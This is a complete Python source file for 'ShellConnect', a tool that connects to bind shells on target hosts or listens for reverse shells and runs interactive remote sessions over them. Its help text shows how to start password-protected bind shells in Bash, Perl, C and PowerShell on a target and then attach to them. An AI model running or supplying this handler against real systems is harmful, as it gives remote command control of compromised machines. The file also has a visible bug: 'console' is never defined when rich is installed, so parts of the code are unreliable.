#!/usr/bin/env python3
"""
ShellConnect - Interactive client for bind and reverse shells.

Handles TCP socket-based shells (not HTTP):
- Bind shells (connect to listening target)
- Reverse shells (listen for incoming connections)
- Raw TCP communication
- Interactive TTY support

Usage:
    # Connect to bind shell
    ./shellconnect.py --bind target.com:4444

    # Listen for reverse shell
    ./shellconnect.py --listen 0.0.0.0:4444

    # With password authentication
    ./shellconnect.py --bind target.com:4444 --password mypass
"""

import argparse
import os
import select
import socket
import sys
import termios
import tty
from typing import Optional, Tuple

try:
    from rich import print as rprint
    from rich.console import Console
    from rich.panel import Panel

    RICH_AVAILABLE = True
except ImportError:
    RICH_AVAILABLE = False
    console = None


class ShellConnection:
    """Handle raw TCP shell connections."""

    def __init__(self, password: Optional[str] = None, verbose: bool = False):
        """Initialize shell connection handler.

        Args:
            password: Optional password for authentication
            verbose: Enable verbose output
        """
        self.password = password
        self.verbose = verbose
        self.sock = None

    def connect_bind_shell(self, host: str, port: int) -> bool:
        """Connect to a bind shell (target is listening).

        Args:
            host: Target hostname/IP
            port: Target port

        Returns:
            True if connected successfully
        """
        try:
            if self.verbose:
                self._print_info(f"Connecting to {host}:{port}...")

            self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.sock.settimeout(10)
            self.sock.connect((host, port))

            if self.verbose:
                self._print_success(f"Connected to {host}:{port}")

            # Send password if required
            if self.password:
                self.sock.send(f"{self.password}\n".encode())

            return True

        except socket.timeout:
            self._print_error(f"Connection timeout to {host}:{port}")
            return False
        except ConnectionRefusedError:
            self._print_error(f"Connection refused by {host}:{port}")
            return False
        except Exception as e:
            self._print_error(f"Connection failed: {e}")
            return False

    def listen_reverse_shell(self, host: str, port: int) -> bool:
        """Listen for reverse shell connection (we are listening).

        Args:
            host: Local interface to bind (0.0.0.0 for all)
            port: Local port to listen on

        Returns:
            True if connection received
        """
        try:
            server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            server.bind((host, port))
            server.listen(1)

            self._print_info(f"Listening on {host}:{port}...")
            self._print_info("Waiting for incoming connection...")

            self.sock, addr = server.accept()

            self._print_success(f"Connection received from {addr[0]}:{addr[1]}")

            # Send password if required
            if self.password:
                self.sock.send(f"{self.password}\n".encode())

            return True

        except PermissionError:
            self._print_error(f"Permission denied to bind port {port}")
            return False
        except OSError as e:
            self._print_error(f"Failed to listen: {e}")
            return False
        except Exception as e:
            self._print_error(f"Listen failed: {e}")
            return False

    def interactive_shell(self) -> None:
        """Start interactive shell session with TTY support."""
        if not self.sock:
            self._print_error("No active connection")
            return

        self._print_success("Interactive shell started. Use Ctrl+C to exit.")
        print()

        # Save terminal settings
        old_tty = None
        if os.isatty(sys.stdin.fileno()):
            old_tty = termios.tcgetattr(sys.stdin)

        try:
            # Set raw mode for proper TTY
            if old_tty:
                tty.setraw(sys.stdin.fileno())

            self.sock.setblocking(False)

            while True:
                # Check for data from socket or stdin
                readable, _, _ = select.select([self.sock, sys.stdin], [], [], 0.1)

                for src in readable:
                    if src is self.sock:
                        # Data from remote shell
                        try:
                            data = self.sock.recv(4096)
                            if not data:
                                self._print_error("\nConnection closed by remote host")
                                return
                            sys.stdout.write(data.decode("utf-8", errors="ignore"))
                            sys.stdout.flush()
                        except Exception:
                            pass

                    elif src is sys.stdin:
                        # Data from user
                        try:
                            data = os.read(sys.stdin.fileno(), 1024)
                            if data:
                                self.sock.send(data)
                        except Exception:
                            pass

        except KeyboardInterrupt:
            print("\n")
            self._print_info("Disconnecting...")

        finally:
            # Restore terminal settings
            if old_tty:
                termios.tcsetattr(sys.stdin, termios.TCSADRAIN, old_tty)

            if self.sock:
                self.sock.close()

    def simple_shell(self) -> None:
        """Simple line-based shell (no TTY)."""
        if not self.sock:
            self._print_error("No active connection")
            return

        self._print_success("Simple shell started. Type 'exit' to quit.")
        print()

        try:
            self.sock.setblocking(True)

            # Read initial banner/prompt
            try:
                self.sock.settimeout(1)
                banner = self.sock.recv(4096).decode("utf-8", errors="ignore")
                if banner:
                    print(banner, end="")
                self.sock.settimeout(None)
            except socket.timeout:
                pass

            while True:
                # Get command from user
                try:
                    cmd = input()
                except (EOFError, KeyboardInterrupt):
                    print()
                    break

                if cmd.strip().lower() in ("exit", "quit"):
                    break

                # Send command
                self.sock.send(f"{cmd}\n".encode())

                # Receive response
                try:
                    self.sock.settimeout(2)
                    response = self.sock.recv(8192).decode("utf-8", errors="ignore")
                    if response:
                        print(response, end="")
                    self.sock.settimeout(None)
                except socket.timeout:
                    pass

        except Exception as e:
            self._print_error(f"Error: {e}")

        finally:
            if self.sock:
                self.sock.close()

    def _print_info(self, msg: str) -> None:
        """Print info message."""
        if RICH_AVAILABLE and console:
            console.print(f"[cyan][*][/cyan] {msg}")
        else:
            print(f"[*] {msg}")

    def _print_success(self, msg: str) -> None:
        """Print success message."""
        if RICH_AVAILABLE and console:
            console.print(f"[green][+][/green] {msg}")
        else:
            print(f"[+] {msg}")

    def _print_error(self, msg: str) -> None:
        """Print error message."""
        if RICH_AVAILABLE and console:
            console.print(f"[red][!][/red] {msg}", style="bold red")
        else:
            print(f"[!] {msg}", file=sys.stderr)


def parse_address(addr: str) -> Tuple[str, int]:
    """Parse host:port address.

    Args:
        addr: Address string in format "host:port"

    Returns:
        Tuple of (host, port)
    """
    if ":" not in addr:
        raise ValueError(f"Invalid address format: {addr}. Expected host:port")

    host, port_str = addr.rsplit(":", 1)
    try:
        port = int(port_str)
    except ValueError:
        raise ValueError(f"Invalid port: {port_str}")

    return host, port


def main():
    """Main entry point."""
    parser = argparse.ArgumentParser(
        description="Interactive client for bind and reverse shells",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Connect to bind shell (target is listening)
  %(prog)s --bind target.com:4444

  # Listen for reverse shell (we are listening)
  %(prog)s --listen 0.0.0.0:4444

  # With password authentication
  %(prog)s --bind target.com:4444 --password mypass

  # Simple mode (no TTY, for compatibility)
  %(prog)s --bind target.com:4444 --simple

  # Verbose output
  %(prog)s --listen 0.0.0.0:4444 --verbose

Generated shells usage:
  # Bash bind shell
  ./bind.sh <password> 4444
  %(prog)s --bind target:4444 --password <password>

  # Perl bind shell
  perl bind.pl <password> 4444
  %(prog)s --bind target:4444 --password <password>

  # C bind shell (compile first)
  gcc -o bind bind.c -lssl -lcrypto && ./bind <password> 4444
  %(prog)s --bind target:4444 --password <password>

  # PowerShell bind shell (Windows)
  powershell -File bind.ps1 <password> 4444
  %(prog)s --bind target:4444 --password <password>
        """,
    )

    mode = parser.add_mutually_exclusive_group(required=True)
    mode.add_argument(
        "--bind", "-b", metavar="HOST:PORT", help="Connect to bind shell (format: host:port)"
    )
    mode.add_argument(
        "--listen",
        "-l",
        metavar="HOST:PORT",
        help="Listen for reverse shell (format: host:port, use 0.0.0.0 for all interfaces)",
    )

    parser.add_argument("--password", "-p", help="Password for shell authentication")

    parser.add_argument(
        "--simple", "-s", action="store_true", help="Use simple mode (line-based, no TTY)"
    )

    parser.add_argument("--verbose", "-v", action="store_true", help="Enable verbose output")

    args = parser.parse_args()

    # Create shell connection
    shell = ShellConnection(password=args.password, verbose=args.verbose)

    try:
        if args.bind:
            # Connect to bind shell
            host, port = parse_address(args.bind)
            if not shell.connect_bind_shell(host, port):
                sys.exit(1)

        elif args.listen:
            # Listen for reverse shell
            host, port = parse_address(args.listen)
            if not shell.listen_reverse_shell(host, port):
                sys.exit(1)

        # Start interactive session
        if args.simple:
            shell.simple_shell()
        else:
            shell.interactive_shell()

    except ValueError as e:
        print(f"Error: {e}", file=sys.stderr)
        sys.exit(1)
    except KeyboardInterrupt:
        print("\nInterrupted by user")
        sys.exit(130)
    except Exception as e:
        print(f"Unexpected error: {e}", file=sys.stderr)
        sys.exit(1)


if __name__ == "__main__":
    main()
